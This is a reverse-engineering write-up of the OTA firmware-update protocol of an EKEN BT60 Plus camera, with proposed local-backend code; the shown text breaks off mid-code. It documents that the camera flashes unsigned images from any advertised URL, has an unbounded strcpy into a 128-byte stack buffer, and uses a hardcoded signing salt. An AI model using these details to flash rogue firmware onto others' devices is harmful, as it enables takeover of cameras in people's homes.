# Firmware update (OTA) — EKEN BT60 Plus / AIWIT-GDXP

Date: 2026-11-30

Status: protocol and package format fully mapped from the camera binary and the
vendor app; the local backend does **not** implement OTA yet, and no vendor OTA
image has been captured. The camera accepts an unsigned record container (see
§3.9), so a locally built image is technically possible.

This document describes how the camera, the vendor cloud and the vendor app
cooperate during a firmware update, and what the local stack has to add to
reproduce it. Addresses are virtual addresses in:

```text
extractions/dump.bin.extracted/B10000/squashfs-root/usr/bin/ciapp
sha256 99567857f19aacb5ad4685b32e127306795032bbadd3dd6d8a40b19c5e351b2e
file offset = vaddr - 0x10000
```

---

## 1. TL;DR

```text
VENDOR CLOUD (api.v2.gdxp.com)                    CAMERA (ciapp)               APP (Kemo Pro 3.5.7)
────────────────────────────────────────────────────────────────────────────────────────────────
1. boot / live / recover_system:
   GET /device_ota_latest/<udid>              ◄────────────────────────────
   {resultCode:0, content:{
      download_url, mcu_ver, firmware_ver}}   ────────────────────────────►
2. camera: URL present?
   (131095 path also needs battery >= 10%)
   state 3 + progress 0..100
   {"what":131096, "uid":sn,
    "content":{"state":3,"progress":N}}       ────────────────────────────►
3. app "update" (or auto if latest==1):
   {"cmd":"ota-download", "udid":APK_…,
    "peer":sn, "content":{type,version,url,
    session_id,mcu_ver,firmware_ver,server}}  ────────────────────────────►
                                              cloud relays as:
                                              {"what":131095, ...}
4. install: states 12, 13, 16/18
   {"what":131096,...}                        ────────────────────────────►
5. camera reports the new version:
   GET /device_update_version_v2/
       <udid>/<mcu_ver>/<firmware_ver>/<sign> ────────────────────────────►
6. reboot; next boot polls /device_ota_latest again
   (the server must stop advertising once the target version is installed)
```

Two independent advertisement paths exist:

- the **camera** reads `GET /device_ota_latest/<udid>` — this is what actually
  triggers the flash;
- the **app** reads `GET attr/dingdong/get_client/<session>/<sn>` and the
  `latest` field of `list_v2` — this is what draws the update UI and sends
  `cmd:ota-download`.

A local deployment that only implements the camera poll can update the camera
without the app; implementing both keeps the vendor app usable.

---

## 2. Evidence base

| Artifact | Identity | Used for |
|---|---|---|
| `extractions/.../B10000/squashfs-root/usr/bin/ciapp` | stripped ELF32 ARM | camera protocol |
| `mobile_app/Kemo+Pro_3.5.7_APKPure/com.eken.aiwit.apk` | vCode 371 / vName 3.5.7, sha256 `5324f525…a5a8b` | app protocol |
| `mobile_app/Kemo+Pro_3.5.7_APKPure/com.eken.aiwit/java_src/` | jadx 1.5.1 output | app endpoints/UI |
| `aiwit_mitm/results/aiwit_mitm/flows.jsonl` | 162 mitmproxy records | **no OTA traffic captured** |
| `network_captures/PCAPdroid_11_Nov_21_48_09.pcap` | decrypted HTTP/2 | `list_v2`, `app_upgrade/v3`; device list empty |

REA/Ghidra was used for the native side (`web_server_send_msg`,
`common_set_upgrade`, `common_i_recover_system`, the download threads, the
131xxx dispatcher). DEX work used jadx plus `dexdump` for obfuscated methods.

Because no OTA exchange was ever captured, the *cloud-side* JSON wrappers
(`ota-state`, `131095` relay) are inferred from the field-for-field match
between the camera handler and the app parser. They are marked as inferred in
§7.

---

## 3. Camera side (`ciapp`)

### 3.1 Command dispatcher

`cmd_process_thread_main` (0x5ca0c) → `FUN_0005c318` (`cmd_server_data_operate`)
→ `FUN_0005c1a0` (`cmd_server_msg_proc`). The last reads `what` and looks it up
in a static table at `.data.rel.ro:0x152e5c` (24 × `{int what; handler}`):

| what | handler | meaning |
|---|---|---|
| 131073 | 0x59998 | device login ack (no-op) |
| 131081 | 0x59998 | standby registration |
| 131087 | 0x5ba88 | status heartbeat |
| 131088 | 0x59998 | keepalive |
| 131090 | 0x5aa8c | preview start / relay tuple |
| 131091 | 0x5aa8c | preview start (relay enable) |
| 131092 | 0x5df68 | `msg_process_set_param` |
| **131093** | **0x5bf38 → 0x5bd38** | **properties report (`firmware_ver`, `mcu_ver`)** |
| 131094 | 0x5a64c | file list |
| **131095** | **0x5bff8** | **OTA start** |
| 131096 | 0x59998 | (camera → server progress; inbound is a no-op) |
| 131097 | 0x5a544 | `info` (TF free space) |
| 131098 | 0x59c88 | file push |
| 131099 | 0x59bec | file delete |
| 131100 | 0x59998 | shutdown |
| 131102 | 0x5a080 | file upload |
| 131103 | 0x59fac | file meta |
| 131104 | 0x59ebc | files |
| **131105** | **0x5bff8** | same handler as 131095 |
| 131107 | 0x59d78 | net check (`time`, `event`) |

132000 is not in this table; it belongs to the 9307/UDP standby path.

### 3.2 The poll: `GET /device_ota_latest/<udid>`

`FUN_00053cd0` (`web_server_send_msg`) is a switch on an HTTP operation code.
Case `0x15` = `REQUEST_OTA_URL`:

```c
case 0x15:
  local_1fac = "REQUEST_OTA_URL";
  strcpy(pcVar26, config_data + 0xa3);        // web_server_url
  sprintf(acStack_838, "/device_ota_latest/%s", 0x1653c3);  // camera UDID
```

Response handling in the same function:

```c
else if ((param_1 == 0x15) &&
         (iVar10 = FUN_00044698(iVar8, "content")) != 0) {
  iVar15 = FUN_00044698(iVar10, "download_url");
  iVar16 = FUN_00044698(iVar10, "mcu_ver");
  iVar10 = FUN_00044698(iVar10, "firmware_ver");
  if (iVar10 && iVar15 && iVar16)
      FUN_0003ebfc(*(char**)(iVar15+0x10),   // download_url
                   *(char**)(iVar16+0x10),   // mcu_ver
                   *(char**)(iVar10+0x10));  // firmware_ver
}
```

Wire contract:

```json
{"resultCode":0,"msg":"","content":{
   "download_url":"http://192.168.1.239:8000/media/fw/<file>.bin",
   "mcu_ver":"<mcu version>",
   "firmware_ver":"<firmware version>"}}
```

- `content` must be an **object**. The current backend returns `[]`, which
  means "no update".
- all three keys must be present; the `if` requires all three non-null.
- an empty/missing `content` is the only "no update" form that is safe.

`FUN_0003ebfc` stores the advertisement:

```c
memcpy(common_data + 0x7a8, download_url, min(strlen, 0x80)); // RAM only
strncpy(other_data + 0x8dc, mcu_ver,      strlen(mcu_ver));
strncpy(other_data + 0x8ec, firmware_ver, strlen(firmware_ver));
FUN_0003e800();  // persist other_data to /etc/other_data.dat (best effort)
```

`download_url` is **not persisted**. The version strings are written to
`other_data.dat` on a read-only squashfs, so the persist usually fails; the
reliable way to stop advertising is for the server to return no URL.

### 3.3 Automatic kickoff: `common_i_recover_system` (0x3d560)

Called from `main` during the boot sequence (after the MCU/XR806 handshake and
device login):

```c
FUN_00053cd0(0x15, 10);                  // fetch URL, retried once
if (common_data[0x7a8] == '\0') { log("get url failed"); return; }
if (common_data._1791_4_ != 0)  { log("is running..."); return; }
device_update_fw(0);                      // stop NN/audio/video (0x2b708)
common_data._1791_4_ = 3;                 // state 3 = downloading
strcpy(common_data + 0x70b, common_data + 0x7a8);
pthread_create(thread_download_fw_main, url);
pthread_create(thread_download_fw_wait_main);
FUN_00051610(0);                          // rtp_send_relay_enable_set(0)
FUN_0005c9cc(5);                          // standby timer tweak
```

`FUN_0003ebfc` copied the URL into `common_data+0x7a8` with a 0x80-byte limit
and persisted only `mcu_ver`/`firmware_ver` to `other_data.dat` (best effort;
the rootfs is read-only squashfs, so this usually fails).

**There is no version comparison.** Any non-empty URL triggers a download and
flash. The server must clear the advertisement once the camera runs the target
version (risk R1).

### 3.4 `device_update_fw` (0x2b708), `upgrade_fw` (0x2b6a0) and the supervisor

`common_i_ops+0x24` is `device_update_fw(int)`:

```c
void device_update_fw(int mode) {        // 0x2b708
  FUN_0001d3d0();
  if (mode == 1) { upgrade_fw(); return; }
  FUN_000287a0();   // fua_nn_stop()
  FUN_000287c0();   // audio stop
  FUN_0001b270();   // fua_video_stop()
}
```

Callers: `main` (writes the pointer into the ops table at `0x16ee0`),
`test_ota_update` (USB factory path, `0x3870c`/`0x38730`/`0x38744`),
`common_i_recover_system` (`0x3d5e0`) and `common_set_upgrade` (`0x3ed3c`).

```c
void upgrade_fw(void) {                  // 0x2b6a0
  DAT_001632dc = 1;                      // "upgrading"
  fua_ota_upgrade();                     // 0x19ff8, write the records
  if (xr806_upgrade_fw() == 0) {         // 0x2b310, SDIO WiFi MCU
      FUN_000405e4(0x12, 100); sleep(1); // state 18 = success
      FUN_000405e4(0x51, 100); sleep(1); // sentinel -> OTA_VERSION report
  }
  sleep(2);
  set_reboot_sys();                      // reboots even if XR806 failed
}
```

The cloud path does **not** call `device_update_fw(1)` directly. A main-loop
supervisor starts `upgrade_fw` on a thread when the download state reaches 4:

```c
void FUN_0002b734(void) {                // called after recover_system
  int st = FUN_0003d528();               // 0 idle, 3 downloading, 4 done, 5 fail
  do {
    if (1 < st - 3U) return;             // st == 5 -> give up
    while ((st = FUN_0003d528()) == 4) {
       if (!DAT_00163670) {
          DAT_00163670 = 1;
          if (!file_length("/tmp/fw_ota.bin")) { LED 0x0b; return; }
          FUN_00018080(upgrade_fw, "upgrade_fw");   // thread
       }
       sleep(5);
    }
    sleep(5);
  } while (1);
}
```

`FUN_0003d528` only exposes the state after
`thread_download_fw_wait_main` sets `common_data[0x707]`.

### 3.5 Cloud/app kickoff: `what:131095`

Handler `FUN_0005bff8` runs on the command channel and calls
`common_set_upgrade(url)` (0x3ecb0):

```c
content = json["content"];
if (!content) goto reply;
url = content["url"];                     // strcpy into a 128-byte stack buffer
if (content["link"]) { memset(buf,0,0x80); strcpy(buf, content["link"]); } // link wins
content["firmware_ver"] -> other_data+0x8ec
content["mcu_ver"]      -> other_data+0x8dc
content["session_id"]   -> common_data+0x89c
content["server"]       -> common_data+0x81c
FUN_0003ecb0(buf);
reply: FUN_0005bf3c(param_1, 3, 0);   // {"what":131095,"uid":…,
                                      //  "content":{"state":3,"progress":0}}
```

`common_set_upgrade`:

```c
if (common_data._1791_4_ != 0) return;          // already running
FUN_0003d2ac();                                 // refresh battery
if (common_data._0_4_ < 10) {                   // battery < 10 %
    log("is lowpower %d < 10, exit");
    FUN_0005de84(0x13, 0); usleep(100000); FUN_0005de84(0x13, 0);
    ... clear server/versions ...
    return;
}
FUN_0003e800();
device_update_fw(0);
... stop relay/stream ...
common_data._1791_4_ = 3;
pthread_create(thread_download_fw_main, url); ...
```

Two operator traps:

- the URL is `strcpy`'d into a **128-byte** stack buffer with no bound check;
  keep `download_url` well under 128 characters;
- on the bench unit the battery ADC may read below 10 %, in which case the
  131095 path refuses. The boot poll has no battery guard.

The `content` keys accepted by 131095 are exactly the keys the vendor app puts
in its `cmd:ota-download` content object (§4.2), which strongly suggests the
cloud relays that object into `what:131095`.

### 3.6 Download threads

```c
thread_download_fw_main(url):                    // 0x384d4
  for (i = 1..5) {
      rc = http_download(url, "/tmp/fw_ota.bin"); // 0x5991c -> 0x591bc
      if (rc >= 0) { state = 4; break; }
      remove("/tmp/fw_ota.bin");
  }
  if (fail) state = 5;

thread_download_fw_wait_main():                  // 0x385e0
  while (1) {
      progress = FUN_000591ac();                 // percent
      FUN_0005de84(state /* 3 */, progress);     // 131096 every 1 s
      if (state == 4 || state == 5) break;
      sleep(1);
  }
  if (state == 4) progress = 100;
  FUN_0005de84(state, progress);
  common_data[0x707] = 1;                        // enables the supervisor
```

`http_download` uses the `eoa` HTTP client: plain `GET`, `Range:
bytes=start-end` only when resuming, accepts `200` (whole) or `206` (partial),
parses `Content-Length`, also handles a chunked body, writes to the file,
`sync()`s, and stores the percentage in `DAT_0017366c` for the progress
callback. It performs **no size, md5 or sha check** — the only integrity check
is the per-record CRC-32 later.

### 3.7 Progress message: `FUN_0005de84` (0x5de84)

```c
if (DAT_001736cc == 0) return -1;      // 8891 cmd channel not connected
DAT_00173674 = 0x20018;                // 131096 == 0x20018
sprintf(buf, "{\"what\":%d, \"uid\":\"%s\", \"content\":{\"state\":%d, \"progress\":%d}}\n",
        131096, <udid>, state, progress);
FUN_000599d4(sock, 131096, buf, len);
```

On the 9307 standby channel `DAT_001736cc` is 0, so progress is lost. The
camera must be on the 8891 TLS command channel for OTA progress.

### 3.8 OTA states observed in this firmware

| state | where (vaddr) | meaning |
|---|---|---|
| 3 | 0x3d560, 0x3ecb0 | downloading, progress 0–100 |
| 4 | `thread_download_fw_main` | download finished, progress 100 |
| 5 | `thread_download_fw_main` | download failed after 5 attempts |
| 10 | app only | `uncompression_failed` (app UI) |
| 11 | 0x2b7f0 | upgrade error |
| 12 | 0x19818, 0x19a50, 0x1a564 | installing, progress % |
| 13 | 0x1a57c | install finished, 100 |
| 14 | 0x1a2f8 | abort/error |
| 16 | 0x1a594 | success (fua/xr806 path) |
| 18 | 0x2b6c8 (`upgrade_fw`) | success immediately before reboot, 100 |
| 19 | 0x3ee00/0x3ee18 | low battery (<10 %), sent twice |

`upgrade_fw()` (0x2b6a0) ends with `FUN_000405e4(0x12,100)` → sleep 1 s →
`FUN_000405e4(0x51,100)` → sleep 2 s → `set_reboot_sys()`. The `0x51`
sentinel makes `FUN_000405e4` call `web_server_send_msg(1,10)` =
`OTA_VERSION`.

### 3.9 Package format and flash layout

`fua_ota_parse_ota_fw` (0x19b6c) scans the downloaded file linearly from
offset 0. It is a flat sequence of records:

```text
record #0:
  +0   u32 type      (LE)
  +4   u32 length    (payload bytes)
  +8   u32 crc32     (zlib.crc32 of the payload only)
  +12  payload[length]
record #1: …
```

- no magic, no index, no trailer, no signature, no md5/sha, no version field;
- records may appear in any order and any subset;
- CRC-32 is the standard reflected CRC-32 (poly `0xEDB88320`, init/xor
  `0xFFFFFFFF`) — identical to Python `zlib.crc32`;
- `fua_ota_parse_ota_fw` verifies each record's CRC while scanning;
  `check_fw` re-reads the written partition and compares CRC again.

`fua_ota_upgrade` (0x19ff8) writes the records:

| type | target | partition |
|---|---|---|
| `0x20201111` | `/dev/mtdblock0` (3 attempts + read-back) | **boot0** (Allwinner BOOT0), single copy |
| `0x20203333` | `/dev/by-name/system` | **system**, shared by both banks |
| `0x20201121` | `/dev/mtdblock2` or `/dev/mtdblock3` | **bootinfo / bootinfo2** (DTB) |
| `0x20204444` | `/dev/mtdblock4` or `/dev/mtdblock5` | **riscv / riscv2** (RISC-V ELF) |
| `0x20201234` | `/dev/by-name/boot` or `boot2` | **boot / boot2** (`ANDROID!` kernel) |
| `0x20205678` | `/dev/by-name/rootfs` or `rootfs2` | **rootfs / rootfs2** (squashfs) |
| `0x20207682` | XR806 over SDIO | **WiFi/BLE MCU firmware** (not a flash partition) |

Bank selection uses the `misc` partition: `get_misc_flag()` reads
`{0xAABBCCDD, u32 slot}`; `set_misc_flag(v)` writes it back.

```text
slot == 0  (dump.bin state):
    bootinfo 0x20201121 -> mtdblock2, root=/dev/mtdblock8
    riscv    0x20204444 -> mtdblock4
    boot     0x20201234 -> by-name/boot
    rootfs   0x20205678 -> by-name/rootfs
    then set_misc_flag(1)

slot == 1:
    bootinfo 0x20201121 -> mtdblock3, root=/dev/mtdblock9
    riscv    0x20204444 -> mtdblock5
    boot     0x20201234 -> by-name/boot2
    rootfs   0x20205678 -> by-name/rootfs2
    then set_misc_flag(0)
```

The bootinfo payload must contain the literal string `root=/dev/mtdblock`;
`fua_ota_update_bootinfo` (0x19e20) overwrites the last digit with `8` (bank 0)
or `9` (bank 1) and recomputes the blob CRC. **The bootinfo record is required
for the bank flip** — without it the update prints success/LEDs but never calls
`set_misc_flag`, so the camera boots the old bank again.

Success LEDs are `0x0C`/`0x0D`/`0x10`; failure is `0x0E`.

#### SPI flash layout (`dump.bin`, 16 MiB)

The boot_param DTBs at `0x10400`, `0x110000`, `0x130000` carry a `/partitions`
node in 512-byte units; the effective table has a `+0xFC000` base shift,
verified against every signature in the dump.

| mtd | name | offset | size | content in `dump.bin` |
|---|---|---|---|---|
| 0 | boot0 | `0x000000` | `0x100000` | `eGON.BT0` (BOOT0 `59d0dc1e01`) |
| 1 | misc | `0x100000` | `0x10000` | `DD CC BB AA 00 00 00 00` → slot 0 |
| 2 | bootinfo | `0x110000` | `0x20000` | DTB, `root=/dev/mtdblock8` |
| 3 | bootinfo2 | `0x130000` | `0x20000` | DTB, `root=/dev/mtdblock9` |
| 4 | riscv | `0x150000` | `0x160000` | RISC-V `e907_rproc` ELF |
| 5 | riscv2 | `0x2B0000` | `0x160000` | second ELF build |
| 6 | boot | `0x410000` | `0x240000` | `ANDROID!` kernel |
| 7 | boot2 | `0x650000` | `0x240000` | second kernel |
| 8 | rootfs | `0x890000` | `0x280000` | squashfs, `ciapp` 2023-08-09 |
| 9 | rootfs2 | `0xB10000` | `0x280000` | squashfs, `ciapp` 2024-04-10 (analysed build) |
| 10 | system | `0xD90000` | `0x180000` | squashfs |
| 11 | user | `0xF10000` | `0x10000` | UDID blob |
| 12 | user2 | `0xF20000` | `0x10000` | UDID mirror |
| 13 | rootfs_data | `0xF30000` | `0x80000` | jffs2 |
| 14 | UDISK | `0xFB0000` | `0x50000` | recordings/config |

Kernel command line (bootinfo DTB, `0x21B24`):

```text
root=/dev/mtdblock8 rootwait init=/pseudo_init rdinit=/rdinit
partitions=boot@mtdblock6:boot2@mtdblock7:rootfs@mtdblock8:rootfs2@mtdblock9:
misc@mtdblock1:rootfs_data@mtdblock13:system@mtdblock10:user@mtdblock11:
user2@mtdblock12:UDISK@mtdblock14
```

Interpretation of the A/B flag: `dump.bin` has `misc = 0` and `rootfs2`
(`0xB10000`) contains the newer 2024 build, so **slot 0 selects bank B**
(`bootinfo2`/`boot2`/`rootfs2`/`riscv2`) and slot 1 selects bank A. The updater
always writes the *other* bank and flips the flag only after a successful
write + CRC read-back.

There is **no UBI, no recovery partition and no dual-boot menu**. `boot0` and
`system` are single copies and are rewritten by any package that contains
them. `boot0` corruption can only be recovered through Allwinner FEL over USB
(the BROM is in ROM); UART is available on the bench unit.

### 3.10 Version reporting

`web_server_send_msg` case 1 `OTA_VERSION`:

```c
sprintf(sign_src, "%s/%s/%s%s",
        udid, mcu_ver(other_data+0x8dc), firmware_ver(other_data+0x8ec),
        "EKDB_ni&Hb&Zt&zz^7qn9");
FUN_00053b3c(sign_src, sign);   // same sign helper as the other endpoints
GET /device_update_version_v2/<udid>/<mcu_ver>/<firmware_ver>/<sign>
```

`what:131093` replies (`FUN_0005bd38`) carry the live versions:

```json
{"what":131093,"uid":"<sn>","properties":{
  "PIR":0,"ring_volume":0,"firmware_ver":"<current>","mcu_ver":"<current>",
  "wifi_ic":"","wifi_dtim":0,"wifi_pm":0,"server_ip":"","rssi":-50,
  "ssid":"","wifi_channel":0,"led_mode":0,"mac":"","device_fault":""}}
```

The backend already sends 131093 during preview start but currently discards
the reply — that is a free version source.

Neither `/device_check` nor `check_server` advertises firmware.
`send_device_check_to_webserver` (0x386ac) calls `FUN_00053cd0(6,5)` and parses
only `content.current_time` / `content.local_time` for clock and timezone
setup. The update triggers are only `/device_ota_latest` and 131095.

### 3.11 USB factory-tool path

The only local apply trigger is the factory tool over USB, not the network:

- `factort_task` (0x2afd8) runs `insmod_usb_stream.sh`, waits for USB, then
  `common_i_device_test_start` (0x40e00) → `device_test_routine` (0x419fc)
  reading `/dev/usb_s_gadget` through `device_test_recv_data` (0x273a0).
- Frame format: `{u32 magic = 0x1e1b9, u32 cmd, u32 len, payload[len]}`, native
  little-endian.
- Sequence:
  1. `cmd 0x53`, payload `"other"` (normal OTA) or `"av"`; clears
     `/tmp/fw_ota.bin` and logs `file_download_start`.
  2. `cmd 7` frames: payload is appended to `/tmp/fw_ota.bin`.
  3. the last data frame must declare `len < 0xff4`; that starts
     `test_ota_update` (0x386ec) → `device_update_fw(...)` → `upgrade_fw()` →
     flash + reboot.
- 8888 is **not** this server: `localServerTask` (0x1c7dc) is a UDP/8888
  wake-up listener (`first byte 0` → `FUN_0002d4f0`). The factory OTA tool is
  USB-only; the `cmd_server_port = 8888` in older `ciconfig.ini` files is the
  TLS command port encoding, a separate thing.

---

## 4. Vendor app side (Kemo Pro 3.5.7)

### 4.1 Endpoints (constants in `p371u1/C15190q.java`)

| Constant | Value | Line |
|---|---|---|
| `f46589Z` | `https://api.v2.gdxp.com/ota_upgrade_v2/` | `C15190q.java:183` |
| `f46594a0` | `…/ota_flag_upgrading/` | `:186` |
| `f46599b0` | `…/ota_get_state/` | `:189` (declared, unused in 3.5.7) |
| `f46604c0` | `…/device_select_version/` | `:192` (declared, unused) |
| `f46612d3` | `…/attr/dingdong/get_client/` | `:663` |
| `f46703y` | `https://api.v2.gdxp.com` (`server` field) | `:102` |
| `f46673q1` | `…/device_update_version_v2` | `:390` |
| `f46635i1` | `…/app_upgrade/v3` | `:366` |

### 4.2 What the app sends

`p294m1/C14244a.java:84-122`:

```java
// every 5 s while the OTA screen is open
{"cmd":"ota-state","udid":<appSN>,"peer":<sn>}

// OTA start
{"cmd":"ota-download","udid":<appSN>,"peer":<sn>,
 "content":{"type":"firmware","version":"1.0.0","url":<download_url>,
            "session_id":<session>,"mcu_ver":<mcu>,"firmware_ver":<fw>,
            "server":"https://api.v2.gdxp.com"}}
```

### 4.3 What the app receives

`p294m1/C14249f.java:1107-1150`:

```java
if (cmd.equals("ota-download") && json.has("mode")) -> ACTION_UPGRADE_START
if (cmd.equals("ota-state")) {
   device.status = json.getInt("state");
   device.sn     = json.getString("udid");
   device.mode   = mode;
   -> ACTION_DEVICE_STATE_MSG      // if status == 2 the screen restarts ota-download
   -> ACTION_UPGRADE_PROGRESS      // err_no + content.state + content.progress
   if (state == 16 || state == 18)
       -> ACTION_UPGRADE_SUCCESS + GET ota_flag_upgrading/…/0
}
```

`com/eken/doorbell/activity/OTAUpgrade.java`:

- every 5 s: `ota-state` request;
- every 10 s: `GET ota_upgrade_v2/{session}/{sn}`; while `content` has
  `firmware_ver` it keeps polling, when it disappears it treats the update as
  done;
- progress UI mapping:

| state | UI |
|---|---|
| 3 | `firmware_downloading` + `progress%` |
| 5 | `ota_downlaod_failed` |
| 8 | `uncompression` |
| 10 | `uncompression_failed` |
| 11, 14 | error |
| 12, 13 | `installing` |
| 16, 18 | `update_success` |
| 19 | `ota_low_power` dialog |

- intent extras: `MCU_VER_EXTRA`, `FIRMWARE_VER_EXTRA`, `DOWNLOAD_URL_EXTRA`,
  `DEVICE_EXTRA`, `extra_upgrade_state`.

### 4.4 Where the advertisement comes from

1. `list_v2` item parser (`classes.dex` @ `0x7e8a54`, `0x7e8a76`, `0x7e8eac`):
   `device_sn`, `firmware_ver` → `setFirmwareVer`, `mcu_ver` → `setMcuVer`,
   `latest` → `setLatest`.
2. `GET attr/dingdong/get_client/{session}/{sn}` → `content` **array**
   (`p312o1/C14624u0.java:3165-3185`):

   ```json
   {"content":[{"device_sn":"EKDB_…","mcu_ver":"…","firmware_ver":"…",
                "download_url":"…","is_force":0}]}
   ```

3. Auto-start condition (`C14624u0.java:3343-3347`):

   ```java
   if (batteryOk && device.getLatest()==1 && device.getStatus()==2
       && !isEmpty(firmwareVer) && !isEmpty(mcuVer) && !isEmpty(downloadURL))
       C14244a.m40319F(sn, "firmware", "1.0.0", downloadURL, session, mcuVer, firmwareVer);
   ```

`Device.status` defaults to **2**, so `latest == 1` plus the three values is
the real gate.

### 4.5 App self-update (separate flow)

`GET /app_upgrade/v3` → `{"version":"371@…","content":"<apk url>","is_toast":1,
"is_force":0|1}` (`APPUpdateUtil.java:60-90`). Observed in the PCAPdroid
capture. Not related to the camera firmware.

---

## 5. Full sequence

| # | Actor | Message | Evidence |
|---|---|---|---|
| 1 | camera → cloud | `GET /device_ota_latest/<udid>` | ciapp 0x53cd0 case 0x15 |
| 2 | cloud → camera | `{"resultCode":0,"content":{"download_url","mcu_ver","firmware_ver"}}` | 0x53cd0 parse |
| 3 | camera internal | state 3 (boot path has no battery guard; 131095 requires ≥10) | 0x3ecb0, 0x3d560 |
| 4 | camera → cloud | `{"what":131096,"uid":sn,"content":{"state":3,"progress":N}}` 1/s | 0x5de84 |
| 5 | camera → cloud | state 4/100 or 5/0 | 0x385e0 |
| 6 | camera internal | supervisor sees state 4 + `/tmp/fw_ota.bin`, starts `upgrade_fw` thread | 0x2b734 |
| 7 | camera internal | `fua_ota_upgrade` writes records (CRC read-back), then `xr806_upgrade_fw`; states 12, 13, 16/18 | 0x19ff8, 0x2b6a0 |
| 8 | camera → cloud | `GET /device_update_version_v2/<udid>/<mcu>/<fw>/<sign>` | 0x53cd0 case 1 |
| 9 | camera internal | `set_reboot_sys()` | 0x2b6a0 |
| 10 | app → cloud | `{"cmd":"ota-download",…}` | C14244a:100 |
| 11 | cloud → camera | `{"what":131095,"uid":sn,"content":{url\|link,mcu_ver,firmware_ver,session_id,server}}` | 0x5bff8 (**relay inferred**) |
| 12 | camera → cloud | `{"what":131095,"uid":sn,"content":{"state":3,"progress":0}}` | 0x5bf3c |
| 13 | cloud → app | `{"cmd":"ota-state","udid":sn,"mode":M,"state":S,"err_no":0,"content":{"state":S,"progress":P}}` | C14249f:1116 (**wrapper inferred**) |
| 14 | app → cloud | `GET /ota_upgrade_v2/<session>/<sn>` every 10 s; empty content ⇒ done | C13916d:4189 |
| 15 | app → cloud | `GET /ota_flag_upgrading/<session>/<sn>/1` then `/0` | C13916d:3985 |

---

## 6. What the local backend does today

| Piece | State |
|---|---|
| `backend/app/main.py:407` `GET /device_ota_latest/{udid}` | returns `_ok([])` — camera treats `content` array as no update |
| `backend/app/main.py:384` `GET /device_update_version_v2/...` | stores `firmware_ver`, already works |
| `backend/app/cloud.py:138` `device_to_dict()` | returns `firmware_ver`, but no `mcu_ver`, `download_url`, `latest`, `is_force` |
| `backend/app/cmd_server.py` `_handle_what()` | handles 131073/131081/131087/131088/131100/132000; **131093 reply discarded**, **131095/131096 unhandled** |
| `backend/app/cmd_server.py` `_dispatch()` | answers any unknown `cmd` with `{"cmd":cmd,"err_no":0}` — an `ota-download` would silently do nothing |
| `backend/app/models.py` `Device` | only `firmware_ver`; no OTA fields |
| vendor app OTA routes | absent (`/attr/dingdong/get_client`, `/ota_upgrade_v2`, `/ota_flag_upgrading`) |
| firmware file storage | no convention (`settings.data_dir / "fw"` does not exist) |
| `aiwit-viewer` | no OTA UI/API; only `InfoRow("Firmware", device.firmware_ver)` |

---

## 7. What the local stack would need

### 7.1 Data model (`backend/app/models.py`)

```python
class Device(SQLModel, table=True):
    ...
    firmware_ver: str = Field(default="")
    # OTA advertisement served by /device_ota_latest
    fw_target_ver: str = Field(default="")
    fw_mcu_ver: str = Field(default="")
    fw_download_url: str = Field(default="")
    fw_force: int = Field(default=0)
```

`init_db()` uses `create_all`, which does not alter existing SQLite tables, so
add a small `PRAGMA table_info(device)` migration for the four new columns.

### 7.2 Camera endpoint (`backend/app/main.py`)

```python
@app.get("/device_ota_latest/{udid}")
@app.get("/device_ota_latest")
def device_ota(udid: str = ""):
    with db_session() as db:
        device = get_device_by_udid(db, udid) or get_device_by_sn(db, udid)
        if device is None or not device.fw_target_ver or not device.fw_download_url:
            return _ok({})                      # "no update"
        if device.firmware_ver == device.fw_target_ver:
            return _ok({})                      # already running target
        return _ok({
            "download_url": device.fw_download_url,
            "mcu_ver": device.fw_mcu_ver,
            "firmware_ver": device.fw_target_ver,
        })
```

**Serving the image needs no new code**: `GET /media/{bucket}/{path}` exists
and supports Range. Drop the file under `backend/data/oss/fw/` and advertise
`http://192.168.1.239:8000/media/fw/<name>.bin`.
`backend/app/oss.py:file_response` resolves the path against `settings.oss_dir`.

The file must be in the record format of §3.9 (no wrapper header). Keep the
`download_url` below 128 characters: the camera copies it into a 128-byte
buffer both in the poll path and in the 131095 handler.

### 7.3 Vendor-app endpoints

```python
@app.get("/attr/dingdong/get_client/{session_id}/{sn}")
def ota_client_info(session_id: str, sn: str):
    with db_session() as db:
        if resolve_session(db, session_id) is None:
            return _fail(10004, "invalid session")
        device = get_device_by_sn(db, sn) or get_device_by_udid(db, sn)
        if device is None or not device.fw_target_ver:
            return _ok([])
        return _ok([{
            "device_sn": sn,
            "mcu_ver": device.fw_mcu_ver,
            "firmware_ver": device.fw_target_ver,
            "download_url": device.fw_download_url,
            "is_force": device.fw_force,
        }])

@app.get("/ota_upgrade_v2/{session_id}/{sn}")
def ota_upgrade_v2(session_id: str, sn: str):
    with db_session() as db:
        if resolve_session(db, session_id) is None:
            return _fail(10004, "invalid session")
        device = get_device_by_sn(db, sn) or get_device_by_udid(db, sn)
        if device is None or not device.fw_target_ver:
            return _ok({})
        return _ok({
            "firmware_ver": device.fw_target_ver,
            "mcu_ver": device.fw_mcu_ver,
            "download_url": device.fw_download_url,
        })

@app.get("/ota_flag_upgrading/{session_id}/{sn}/{flag}")
def ota_flag(session_id: str, sn: str, flag: int):
    with db_session() as db:
        if resolve_session(db, session_id) is None:
            return _fail(10004, "invalid session")
        return _ok([])
```

Clearing the advertisement when the update finishes belongs in the
`device_update_version_v2` handler and in the 131096 success branch.

### 7.4 Command channel (`backend/app/cmd_server.py`)

In `_handle_what()`, attach to the existing `if what == 131073 / elif …` chain:

```python
elif what == 131093:
    props = msg.get("properties") or {}
    fw = str(props.get("firmware_ver") or "")
    mcu = str(props.get("mcu_ver") or "")
    if fw or mcu:
        with db_session() as db:
            device = get_device_by_sn(db, peer) or get_device_by_udid(db, peer)
            if device is not None:
                if fw:
                    device.firmware_ver = fw
                if mcu:
                    device.fw_mcu_ver = mcu
                if fw and fw == device.fw_target_ver:
                    device.fw_target_ver = ""      # done: stop advertising
                db.add(device)
                db.commit()

elif what == 131096:
    content = msg.get("content") or {}
    try:
        state = int(content.get("state", 0))
        progress = int(content.get("progress", 0))
    except (TypeError, ValueError):
        return
    log.info("camera %s OTA state=%s progress=%s", peer, state, progress)
    for app in list(self.clients):
        if app.role == "app":
            await self._send(app, {
                "cmd": "ota-state", "udid": peer, "mode": 0,
                "state": state, "err_no": 0,
                "content": {"state": state, "progress": progress},
            })
    if state in (16, 18):
        with db_session() as db:
            device = get_device_by_sn(db, peer) or get_device_by_udid(db, peer)
            if device is not None:
                device.fw_target_ver = ""
                db.add(device)
                db.commit()
```

In `_dispatch()`, before the catch-all:

```python
if cmd == "ota-download":
    peer = str(msg.get("peer") or "")
    content = msg.get("content") or {}
